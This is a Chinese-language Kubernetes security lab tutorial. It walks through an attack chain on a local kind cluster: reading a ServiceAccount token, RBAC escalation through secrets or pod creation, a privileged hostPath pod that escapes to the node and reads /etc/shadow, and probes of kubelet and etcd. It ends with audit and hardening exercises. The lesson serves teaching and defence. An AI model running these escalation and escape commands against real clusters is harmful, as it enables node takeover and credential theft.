Kubernetes 攻击面
========================================

本节导学
----------------------------------------
学完这一节，你能在一个干净的集群里回答三个问题：这个低权限 ServiceAccount 能做什么、从它能走到哪一步、走到最后一步时宿主机会不会一起失守。你会用 kind 在本地起一个集群，从"只有 ``get pods``"的身份出发，走完一条从 RBAC 提权到容器逃逸的完整链路。

前置知识来自 ``basic/os`` 的 Linux 权限与 ``k8s/conception`` 的集群组件。真实工作中这一步对应两件事：云上拿到一个 Pod shell 之后的权限评估，以及集群上线前的 RBAC 复核。

原理
----------------------------------------
Kubernetes 的安全模型建立在"组件之间互不信任"之上：API Server 负责认证与准入，kubelet 管节点上的 Pod 生命周期，etcd 保存全部状态，ServiceAccount 为工作负载提供身份。任何请求都要先回答"你是谁"，再回答"你能做什么"，前者靠证书、令牌或 OIDC，后者靠 RBAC。

类比是一栋写字楼：API Server 是物业前台，每个租户进来先刷卡（认证），前台查一张权限表决定能不能进某层某间（RBAC），保洁和维修（kubelet）各有自己的钥匙，而配电间（etcd）里放着所有人的门禁记录。

因果链是这样的：集群里"身份"是一张可以复制的令牌，默认挂在每个 Pod 的固定路径上。一旦某个令牌被打到，攻击者就获得了这个工作负载的全部 API 权限；而如果这个身份又能读 Secret、能建 Pod，权限就会自我放大——读到别人的令牌，或建一个特权 Pod 把宿主拉进来。提权不是靠一个漏洞，而是靠一条"动词加资源"的组合。

分类与判断
----------------------------------------
按攻击者所处位置分四类，每类的判据：

- 入口面：API Server（6443）、kubelet（10250）、etcd（2379）、Dashboard 与 Ingress。判据是未带凭据的 ``curl`` 是否返回 200 而不是 401/403。
- 身份面：Pod 内的 ServiceAccount 令牌、``.kube/config`` 泄露、云上节点角色。判据是 ``kubectl auth can-i --list`` 输出里有没有写动作或读 Secret。
- 隔离面：``privileged``、``hostPath``、``hostPID``、危险 capability、runtime socket。判据是 ``kubectl get pod -o yaml`` 的 ``securityContext`` 与 ``volumes``。
- 持久化面：DaemonSet、准入 Webhook、CRD 加 Controller、静态 Pod、CronJob。判据是"这个对象能不能在无人干预下反复重建"。前三类是"进去"的方式，这一类是"留下"的方式，演练常漏掉它。

前置知识速查
----------------------------------------
- 看身份：``kubectl auth whoami``，或在 Pod 内读 ``/var/run/secrets/kubernetes.io/serviceaccount/token``。
- 看权限：``kubectl auth can-i --list``，输出按资源分组，``*`` 表示通配。
- 看绑定关系：``kubectl get rolebinding,clusterrolebinding -A -o wide``。
- 看 Pod 配置：``kubectl get pod POD -o yaml | grep -A20 securityContext``。
- 直接调 API：``curl -k -H "Authorization: Bearer TOKEN" https://TARGET:6443/api/v1/namespaces/default/pods``；审计日志重点看 ``verb`` 与 ``user.username`` 两列。

环境准备
----------------------------------------
本地用 kind 起一个多节点集群，起停都在一分钟内，适合反复做实验。

::

    kind create cluster --name lab --config kind-multi.yaml   # 一控制面加两工作节点
    kubectl get nodes && kubectl cluster-info
    go install github.com/aquasecurity/kube-hunter@latest
    # CDK 从 release 页取对应架构的二进制，只在自己的集群里跑

应看到：三个节点全部 ``Ready``，``cluster-info`` 指向 ``https://127.0.0.1:PORT``。``PORT`` 由 kind 自动分配，用 ``kubectl config view`` 查看；节点的 ``kind`` 配置项写在 ``kind-multi.yaml`` 里，``role`` 依次为 control-plane、worker、worker。

分步实操
----------------------------------------
第一步：建立一个零权限身份
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
先造一个"只能看自己命名空间 Pod"的身份，后面所有提权动作都从它出发。

::

    kubectl create namespace lab
    kubectl -n lab create serviceaccount low
    kubectl -n lab create role podreader --verb=get,list --resource=pods
    kubectl -n lab create rolebinding low-podreader --role=podreader --serviceaccount=lab:low

    kubectl -n lab run probe --image=alpine:3.20 --restart=Never \
      --overrides='{"spec":{"serviceAccountName":"low"}}' -- sleep 3600
    kubectl -n lab get pod probe

应看到：``probe`` 处于 ``Running``。这个 Pod 就是我们的"立足点"，令牌自动挂在固定路径上。

第二步：从 Pod 内看清自己的权限
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
::

    kubectl -n lab exec -it probe -- sh
    # 容器内
    TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
    APISERVER=https://kubernetes.default.svc
    CACERT=/var/run/secrets/kubernetes.io/serviceaccount/ca.crt

    kubectl --token="$TOKEN" --server=$APISERVER --certificate-authority=$CACERT auth can-i --list

应看到：输出里只有 ``pods`` 的 ``get``、``list``，其余是 ``selfsubjectaccessreviews`` 一类只读元操作。判读要点是"有没有 Secret、有没有 create"，这两项决定后面能不能自己放大权限。

第三步：直接调 API 确认边界
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
::

    curl -s --cacert $CACERT -H "Authorization: Bearer $TOKEN" \
      $APISERVER/api/v1/namespaces/lab/pods | head -20

    curl -s -o /dev/null -w "%{http_code}\n" --cacert $CACERT \
      -H "Authorization: Bearer $TOKEN" $APISERVER/api/v1/namespaces/lab/secrets

应看到：第一条返回 Pod 列表 JSON；第二条返回 ``403``。这个 403 就是"提权的起点"——它说明设计上不允许，而不是不可能。

第四步：RBAC 提权的两条真实路径
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
路径一，读 Secret 拿到别人的令牌。假设这个身份被误授了 ``secrets get``：

::

    kubectl -n lab create role secretreader --verb=get,list --resource=secrets
    kubectl -n lab create rolebinding low-secretreader --role=secretreader --serviceaccount=lab:low
    # 回到容器内
    kubectl --token="$TOKEN" --server=$APISERVER --certificate-authority=$CACERT \
      -n lab get secrets -o jsonpath='{.items[*].metadata.name}'

应看到：列出该命名空间全部 Secret，包括其他工作负载的 ServiceAccount 令牌。把这些令牌拿去 ``auth can-i --list``，通常会看到一个权限更大的身份——这就是"权限自我放大"。

路径二，建 Pod 把宿主拉进来。若身份具备 ``pods create``：

::

    kubectl -n lab create role podmaker --verb=create --resource=pods
    kubectl -n lab create rolebinding low-podmaker --role=podmaker --serviceaccount=lab:low

    # --privileged 是 kubectl run 的真实开关，hostPID 与 hostPath 用 overrides 补
    kubectl -n lab run escape --image=alpine:3.20 --restart=Never --privileged \
      --overrides='{"spec":{"hostPID":true,"volumes":[{"name":"h","hostPath":{"path":"/"}}],
      "containers":[{"name":"escape","image":"alpine:3.20","command":["sleep","3600"],
      "securityContext":{"privileged":true},"volumeMounts":[{"name":"h","mountPath":"/host"}]}]}}'

应看到：Pod 创建成功。这一步把集群权限问题转化成了节点权限问题：``/host`` 是宿主根目录，``hostPID`` 让 ``ps`` 能看到宿主进程。

第五步：在特权 Pod 里确认逃逸成立
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
::

    kubectl -n lab exec -it escape -- sh
    head -1 /host/etc/shadow
    ps aux | head -5
    ls /host/etc/kubernetes/manifests

应看到：能读宿主 ``shadow``；``ps`` 里出现节点上的系统进程；``manifests`` 目录存在（kind 节点上是静态 Pod 目录）。判读标准是"最严重的一条"：能写 ``/host/etc/kubernetes/manifests`` 就等于能在节点上拉起任意静态 Pod，属于完整失守。

第六步：kubelet 与 etcd 两个旁路
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
即使 API Server 收紧，节点上的组件仍可能是入口。

::

    # kubelet 只读接口（未开启认证时）
    curl -sk https://TARGET:10250/pods | head
    # nodes/proxy 子资源可绕过 API Server 审计；etcd 未启用双向 TLS 时可直读全部状态
    kubectl --token="$TOKEN" get --raw "/api/v1/nodes/NODE_NAME/proxy/pods" | head
    ETCDCTL_API=3 etcdctl --endpoints=http://TARGET:2379 get /registry/secrets --prefix --keys-only | head

应看到：kubelet 返回 Pod 列表说明认证没开；``nodes/proxy`` 能通说明这个身份的 Role 里带了 ``nodes/proxy``；etcd 能列 key 说明数据面完全暴露。判读时把这三条当成"独立入口"，而不是同一条链的延续。

第七步：用工具做一遍交叉验证
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
::

    kube-hunter --remote TARGET
    kube-hunter --internal          # 在 Pod 内跑，从集群内部视角扫
    ./cdk evaluate                  # 容器内评估：能力、挂载、socket、逃逸面

应看到：``kube-hunter`` 按严重级别列出发现（如 ``Unauthenticated access to Kubelet``）；``cdk evaluate`` 输出一张"这个容器能做什么"的清单，包括是否有 docker.sock、是否 privileged。判读要点是"工具结论要被上一步的手工命令复现"，复现不了的就是误报。

第八步：在审计日志里找到自己
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
::

    grep -E '"verb":"(create|get|exec)"' audit.log | tail -5
    grep '"resource":"secrets"' audit.log | tail -5

应看到：``create pods``、``get secrets``、``pods/exec`` 三类事件都带 ``user.username`` 与来源 IP。判读标准是"每一次提权动作都能对上一条审计记录"，这条对不上，说明审计策略漏了该资源。

验证与判读
----------------------------------------
按能力递增排出的判据序列：能读同命名空间 Secret → 能读他命名空间 Secret → 能建特权 Pod → 能写节点静态 Pod 目录 → 能触达 kubelet 或 etcd。走到第三级就已经是集群级风险。

失败先查三件事：``auth can-i`` 与真实请求是否一致（可能是聚合 API 或 webhook 在拦）；目标命名空间是否有 ResourceQuota 或 PodSecurity 拒绝（看 ``kubectl describe pod`` 的 Events）；节点上是否装了 SELinux/AppArmor 导致容器内命令静默失败。

常见坑
----------------------------------------
- 只在 default 命名空间做实验：RoleBinding 的作用域是命名空间，换个 namespace 结论就反了。
- 把 ``auth can-i`` 当最终结论：它不覆盖聚合 API、不完全覆盖子资源，真实请求才算数。
- 忽略 ``automountServiceAccountToken``：很多"没有权限"其实是因为令牌压根没挂进去。
- 认为关闭匿名认证就安全：``nodes/proxy`` 与 kubelet 认证是两条独立的路。
- 逃逸实验做完不清理：特权 Pod 留在集群里，等于自己埋了一个后门。

练习
----------------------------------------
1. 找出集群里所有能 ``get secrets`` 的 ServiceAccount，并列出各自的绑定来源。
2. 只给 ``pods/exec`` 一个动词，构造一条提权链并说明每一步依赖。
3. 用 ``kubectl-who-can`` 或 ``rakkess`` 复核你的实验集群，对比手工结论差异。
4. 写一条 Kyverno 或 OPA 策略，拒绝所有 ``privileged`` 与 ``hostPath: /`` 的 Pod，并验证被拒。
5. 组合题：一个身份同时有 ``serviceaccounts/token create`` 与 ``pods create``，说明它能否在无 Secret 读权限的情况下拿到集群管理员，给出判定依据。

小结
----------------------------------------
集群攻击的主线是身份：令牌可复制、权限可放大、Pod 可把节点拉进来。判据看三点：能不能读 Secret、能不能建特权 Pod、能不能碰节点目录。防御对应三件事：令牌不自动挂载、RBAC 不给写与 Secret 的默认权限、准入层禁掉特权与宿主挂载。

参考链接
----------------------------------------
- `Kubernetes Security <https://kubernetes.io/docs/concepts/security/>`_
- `Pod Security Standards <https://kubernetes.io/docs/concepts/security/pod-security-standards/>`_
- `kube-hunter <https://github.com/aquasecurity/kube-hunter>`_
- `CDK <https://github.com/cdk-team/CDK>`_
